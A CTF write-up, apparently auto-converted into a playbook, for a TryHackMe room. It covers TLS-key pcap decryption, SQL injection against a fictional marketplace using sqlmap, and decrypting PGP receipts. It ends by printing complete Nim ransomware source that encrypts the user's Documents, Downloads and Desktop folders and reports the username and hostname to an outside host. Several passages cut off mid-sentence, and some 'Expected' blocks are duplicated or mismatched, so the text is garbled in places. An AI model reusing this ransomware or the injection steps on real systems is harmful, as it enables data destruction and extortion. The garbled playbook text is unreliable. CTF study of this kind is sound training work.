# TryHackMe | TryHack3M: Sch3Ma D3Mon | Write-Up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F30C2164C29856E2`
> Repository: url/blog-michweb-de-c38b12e5da
> Original path: https://blog.michweb.de/2024/05/30/tryhackme-tryhack3m-sch3ma-d3mon-write-up/
> Source: https://blog.michweb.de/2024/05/30/tryhackme-tryhack3m-sch3ma-d3mon-write-up/
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

After weeks of meticulous observation and planning, we pinpointed the public computer that the suspect uses to access their website. The computer is located in a quiet corner of the local library. Although the computer has a warning sign that all computer activity is monitored, the suspect doesn’t seem to care. They only check for installed key loggers before establishing a VPN connection and logging in to their criminal marketplace. This time, we were ready: We have set the browser to log the session’s TLS keys; this logging was achieved by adding an extra option to the browser shortcut. Executing chromium --ssl-key-log-file=~/ssl-key.log dumps the TLS keys to the ssl-key.log file. We were

## Concept

After weeks of meticulous observation and planning, we pinpointed the public computer that the suspect uses to access their website. The computer is located in a quiet corner of the local library. Although the computer has a warning sign that all computer activity is monitored, the suspect doesn’t seem to care. They only check for installed key loggers before establishing a VPN connection and logging in to their criminal marketplace. This time, we were ready: We have set the browser to log the session’s TLS keys; this logging was achieved by adding an extra option to the browser shortcut. Executing chromium --ssl-key-log-file=~/ssl-key.log dumps the TLS keys to the ssl-key.log file. We were

## Objective

Reproduce the documented solution for TryHackMe | TryHack3M: Sch3Ma D3Mon | Write-Up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- What is the suspect’s username?
- Unlisted
- What’s the hidden path?
- What is the malware’s location?

## Tools

sqlmap, file, wireshark, john

## Phases

### analysis: What is the suspect’s username?

To find the user’s username, I had to read the data they sent to the server. To be able to read the data, I had to import the ssl-key. The pcap file without the ssl-key.* Importing the ssl-key.* Viewing the pcap with the ssl-key.* To get the username of the user, I searched for instances where they sent data via POST request using the filter http.request.method == "POST". Fortunately, the user did make such a request to /login.php. Viewing POST requests made by the user.* I followed that HTTP st

**Expected:** POST /login.php?msg=1 HTTP/1.1
Host: {target_ip}:8443
Connection: keep-alive
Content-Length: 35
Cache-Control: max-age=0
sec-ch-ua: "Not(A:Brand";v="24", "Chromium";v="122"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Linux"
Upgrade-Insecure-Requests: 1
Origin: https://{target_ip}:8443
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{target_ip} Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: https://{target_ip}:8443/login.php?msg=1
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Cookie: PHPSESSID=5ebdc3db7dbc103b5f56ed1e2bcd6610

uid=lannister&password=<REDACTED_SECRET> 302 Found
Date: Tue, 09 Apr 2024 08:45:17 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP

### analysis: Unlisted

Now that you have access to the product page, you’ve taken some time to investigate any possible vulnerabilities in the application. You go through your toolkit until you begin to test if the application is vulnerable to SQL injection. You do this by searching for '; when you do this search, you see the following error: This error implies that the database interpreted your string, making the application vulnerable to an SQL injection attack. But what can you do with this vulnerability? Given thi

Documented artifact:
POST /searchproducts.php HTTP/1.1
Host: {target_ip}:8000
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 15
Origin: http://{target_ip}:8000
Connection: keep-alive
Referer: http://{target_ip}:8000/searchproducts.php
Cookie: PHPSESSID=fefeff0b8401cdb14de5ecc29f7bb581
Upgrade-Insecure-Requests: 1

searchitem=test

**Expected:** returned the following: There are two important notes to consider as you tweak your exploit code.

### analysis: What’s the hidden path?

Having a foothold, I could search for the *hidden path*. For that, I started by printing all tables using: sqlmap -r req.txt -D mayh3Mmarketplace --tables Printing all tables of mayh3Mmarketplace.* As always, I dumped the *users* tables and tried to crack all passwords in the process using: sqlmap -r req.txt -D mayh3Mmarketplace -T users --dump Unfortunately, only one user was present, and I already knew their password. Dumping all users.* Then I dumped the *streak_stats* and the *easter_egg* ta

**Expected:** +-------------------+
| easter_egg        |
| leaderboard_stats |
| member_stats      |
| products          |
| room_stats        |
| streak_stats      |
| transactions      |
| unlisted_products |
| users             |
+-------------------+

### analysis: What is the malware’s location?

To find the malware’s location, I had to open the receipt. And to open the receipt, I had to find it, find its passphrase, and actually open it. Finding the receipt was easy by doing some navigation using the previous method. Listing all files and directories in the home directory.* As the instructions suggested, the receipts were in the /home directory. Listing all receipts.* There were quite a few of them. As the instructions said, the passphrases for the receipts are the sender’s BTC addresse

Documented artifact:
-----BEGIN PGP MESSAGE-----

jA0ECQMCzG+DWvV2c6T/0sDnAQIVxYgZ90PIEq0zsLh6kmg50TFCznUDxxkzLGSy
hYe4byHLlXIg/ZXxRIwcgjMmyGhNadEn/jFHKA/Weuv9D6UgvTgGZdyfduoOPm0N
w0zuPf8nkzZgTdxjyySMsm9rIGOwXjF/OvaSGb48JKq+ia/WUIZrNVV6ANbKcRc4
nuKWM5pRFK0aVK9hcHLlEwjeA2Kf6nvmpBAd6ID/lfDin72d2uFb7TtQMtJQ6ixT
+5lkNpaDmS5SrCYMI1bZOQ0RhFCSowdjRpsHH9URKgijwoJ+kAjZBPv9G/9Vb0Ql
gcOFQzSNX+7RsYcq7nUQnR7/b1u1mdFycQ7ipYtXeQotIztbRkGIktPhnYtv+WQ4
+XVHW2ub7cEf5vivDKP1tZ5KyyrAxXqE8BZ0aG6aD0bzWjLMZrjHv2PxbbUMS4A/
5MOPGqiuhkRL9E5zxVT+vCAinSrLqsqpRU5PRqLJB8gNXe+o4fR2+M1OEBlXq0DC
ezLV8FNbsfML/EE9Q92iK7yc0FKIsZwqtgZ6okwo/5tf9lqNZIl88eaGigtmMiLF
o1+wH8fjeoIN
=gihR
-----END PGP MESSAGE-----

**Expected:** +--------------------+------------------------------------+
| transaction_number | bcoin_sender_address               |
+--------------------+------------------------------------+
| 2999992            | VqJABTN4tNF7xgGS4uBvnsmWEMtY1e5aF2 |
| 2999993            | utEBtAFYFgNM5vB2naSV4xqe7m4WN1GJTs |
| 2999994            | EaNqVM2JNmW7eY1gSAt5TBuGBFt44vxFns |
| 2999995            | tu1nEFs244mJ7xSYvG5FAMNqVeTgNBtWBa |
| 2999996            | StN5NJavqY17FFWEgmneMGs2uTxAtVBB44 |
| 2999997            | N5aTtgnFvMuNB4eWtG2J7qYFSEAmBxs14V |
| 2999998            | tJS45qAF1gMumGxFstTEVBWBve2YN7nNa4 |
| 2999999            | MFa7N2u1Egnt4Ymse5GS4TFtBVJvBqANWx |
| 3000000            | eqFN5vBg4n2t4xGsJF7BYNWMtTaVA1muES |
+--------------------+------------------------------------+

### analysis: What is the malware’s location? (command 2)

To find the malware’s location, I had to open the receipt. And to open the receipt, I had to find it, find its passphrase, and actually open it. Finding the receipt was easy by doing some navigation using the previous method. Listing all files and directories in the home directory.* As the instructions suggested, the receipts were in the /home directory. Listing all receipts.* There were quite a few of them. As the instructions said, the passphrases for the receipts are the sender’s BTC addresse

Documented artifact:
gpg: AES256.CFB encrypted data
gpg: encrypted with 1 passphrase
--- Mayh3M Marketplace ---
    Invoice: 3000000
    Date: 04/02/2024 06:28:48

Transaction Details: Purchase made through our online store front!
Transaction Number: 3000000
Sender Address: eqFN5vBg4n2t4xGsJF7BYNWMtTaVA1muES
Recipient Address: tWuNGTaSBNJq7mvxF5AetFg4B2VE41MnYs
Transaction Time: 04/02/2024 06:28:48
Product: /home/products/malware/4sale/pal4t1n3/MisterMeist3r/2DC6C0

Total Amount: 865345

Thank you for supporting a local business. For any inquiries, please contact our support team at support@mayh3Mmarketplace.com.

**Expected:** +--------------------+------------------------------------+
| transaction_number | bcoin_sender_address               |
+--------------------+------------------------------------+
| 2999992            | VqJABTN4tNF7xgGS4uBvnsmWEMtY1e5aF2 |
| 2999993            | utEBtAFYFgNM5vB2naSV4xqe7m4WN1GJTs |
| 2999994            | EaNqVM2JNmW7eY1gSAt5TBuGBFt44vxFns |
| 2999995            | tu1nEFs244mJ7xSYvG5FAMNqVeTgNBtWBa |
| 2999996            | StN5NJavqY17FFWEgmneMGs2uTxAtVBB44 |
| 2999997            | N5aTtgnFvMuNB4eWtG2J7qYFSEAmBxs14V |
| 2999998            | tJS45qAF1gMumGxFstTEVBWBve2YN7nNa4 |
| 2999999            | MFa7N2u1Egnt4Ymse5GS4TFtBVJvBqANWx |
| 3000000            | eqFN5vBg4n2t4xGsJF7BYNWMtTaVA1muES |
+--------------------+------------------------------------+

### exploitation: Reading the source code, what file type is added to the end of encrypted files?

I printed the source code. It can be seen below: Line 59 contains the file ending. Answer: .boogey

```c
import os                                                                                                                                                                   
import strformat                                                                                                                                                            
import httpclient                                                                                                                                                           
import nimcrypto
import base64
import json
import winim

# Added function to check for the debug mode in the config file
func isDebugEnabled(): bool =
  let configFile = getCurrentDir() & DirSep & "config.json" # Assuming JSON format for simplicity
  if fileExists(configFile):
    let configContent = readFile(configFile)
    let configJson = parseJson(configContent)
    if "debug" in configJson:
      return configJson["debug"].getBool()
  return false

func toByteSeq*(str: string): seq[byte] {.inline.} =
    @(str.toOpenArrayByte(0, str.high))

proc change_wp(isDebug: bool): void =
  if not isDebug:
    var client = newHttpClient()
    var user = getEnv("USERNAME")
    var hostname = getEnv("COMPUTERNAME")
    var report_url = fmt"http://{target_ip}/aaaaa_ransom.jpg?user={user}&hostname={hostname}"
    var req = client.getContent(report_url)

    var dump = getTempDir() & "paymeboogey.jpg"
    writeFile(dump, req)

    SystemParametersInfoA(SPI_SETDESKWALLPAPER, 0, cast[PVOID](dump.cstring), SPIF_UPDATEINIFILE or SPIF_SENDCHANGE)

proc recursive(path: string, isDebug: bool): void =
  for file in walkDirRec path:
    let fileSplit = splitFile(file)
    let password: <REDACTED_SECRET> = "myKey"
    if fileSplit.ext != ".boogey" and fileSplit.ext != ".ini":
      echo fmt"[*] Encrypting: {file}"
      var
          inFileContents: string = readFile(file)
          plaintext: seq[byte] = toByteSeq(inFileContents)
          ectx: CTR[aes256]
          key: array[aes256.sizeKey, byte]
          iv: array[aes256.sizeBlock, byte]
          encrypted: seq[byte] = newSeq[byte](len(plaintext))

      iv = [byte 183, 142, 238, 156, 42, 43, 248, 100, 125, 249, 192, 254, 217, 222, 34, 12]
      var expandedKey = sha256.digest(password)
      copyMem(addr key[0], addr expandedKey.data[0], len(expandedKey.data))

      ectx.init(key, iv)
      ectx.encrypt(plaintext, encrypted)
      ectx.clear()

      if not isDebug:
        let encodedCrypted = encode(encrypted)
        let finalFile = file & ".boogey"
        moveFile(file, finalFile)
        writeFile(finalFile, encodedCrypted)

let debugEnabled = isDebugEnabled()
change_wp(debugEnabled)
var path = getHomeDir() & "Documents"
recursive(path, debugEnabled)
path = getHomeDir() & "Downloads"
recursive(path, debugEnabled)
path = getHomeDir() & "Desktop"
recursive(path, debugEnabled)
```

## Source

- Repository: `url/blog-michweb-de-c38b12e5da`
- Path: `https://blog.michweb.de/2024/05/30/tryhackme-tryhack3m-sch3ma-d3mon-write-up/`
- Commit: ``
- URL: https://blog.michweb.de/2024/05/30/tryhackme-tryhack3m-sch3ma-d3mon-write-up/

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
